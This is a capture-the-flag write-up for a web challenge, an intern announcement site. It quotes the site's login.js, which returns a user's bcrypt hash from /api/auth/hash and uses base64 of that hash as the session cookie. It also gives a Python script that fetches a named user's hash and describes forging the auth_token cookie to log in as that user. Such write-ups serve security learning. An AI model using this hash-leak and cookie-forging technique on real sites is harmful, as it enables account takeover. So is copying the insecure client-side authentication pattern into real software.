# Challenge overview
It's a simple announcement website used by interns. Right after logging in, we can see a message by Alex Rivera, which is readable only for senior interns.

<img width="1856" height="963" alt="image" src="https://github.com/user-attachments/assets/e522a998-905c-44a4-a13b-98f7c3f285ad" />

# Solution
- We can find the login.js file at the /login endpoint:
```js
document.addEventListener('DOMContentLoaded', function () {
    const form      = document.getElementById('login-form');
    const errorEl   = document.getElementById('error-message');
    const submitBtn = document.getElementById('submit-btn');

    form.addEventListener('submit', async function (e) {
        e.preventDefault();

        const username = document.getElementById('username').value.trim();
        const password = document.getElementById('password').value;

        clearError();

        if (!username || !password) {
            showError('Please enter your username and password.');
            return;
        }

        setLoading(true);

        try {
            // Step 1: Retrieve the stored password hash for the given username.
            const hashRes = await fetch('/api/auth/hash', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ username }),
            });

            if (!hashRes.ok) {
                throw new Error('Invalid username or password.');
            }

            const { hash } = await hashRes.json();

            // Step 2: Compare the entered password against the retrieved hash client-side.
            const isValid = await bcrypt.compare(password, hash);

            if (!isValid) {
                throw new Error('Invalid username or password.');
            }

            // Step 3: Authenticate the session using the hash as a token, then redirect.
            const token = btoa(hash);
            document.cookie = `auth_token=${token}; path=/; SameSite=Lax`;
            window.location.href = '/announcements';

        } catch (err) {
            showError(err.message || 'Authentication failed. Please try again.');
            setLoading(false);
        }
    });

    function showError(msg) {
        errorEl.textContent = msg;
        errorEl.style.display = 'block';
    }

    function clearError() {
        errorEl.style.display = 'none';
    }

    function setLoading(on) {
        submitBtn.disabled = on;
        submitBtn.textContent = on ? 'Signing in…' : 'Sign In';
    }
});

```

- Here we can see the authentication process and another endpoint which returns the hashed password as JSON if you provide it with a valid username.
This gives us a way to get the hashed password of any user, and the rest of code makes it really useful. On the website, the auth_token cookie is basically just the hashed password converted to Base64, which we can totally remake ourselves.

My simple code just sends a request in the format that the endpoint expects:
```py
import requests

URL = "https://zhrngmkn.web.ctf.uscybergames.com"

res = requests.post(URL + "/api/auth/hash", headers={'Content-Type': 'application/json'}, json={"username":"alex.rivera"})

print(res.text)
```

- Based on the format of username in placeholder on the login page, I managed to send a valid request to /api/auth/hash and get the hashed password.

<img width="726" height="52" alt="image" src="https://github.com/user-attachments/assets/4f173cba-36c6-41ef-a05c-e7a7e7e1ce87" />


- The final step was to convert the hash to Base64 and set it as the value of the page's auth_token cookie.

<img width="1856" height="963" alt="image" src="https://github.com/user-attachments/assets/f1728904-0691-4c2d-995c-d5f364423c6c" />

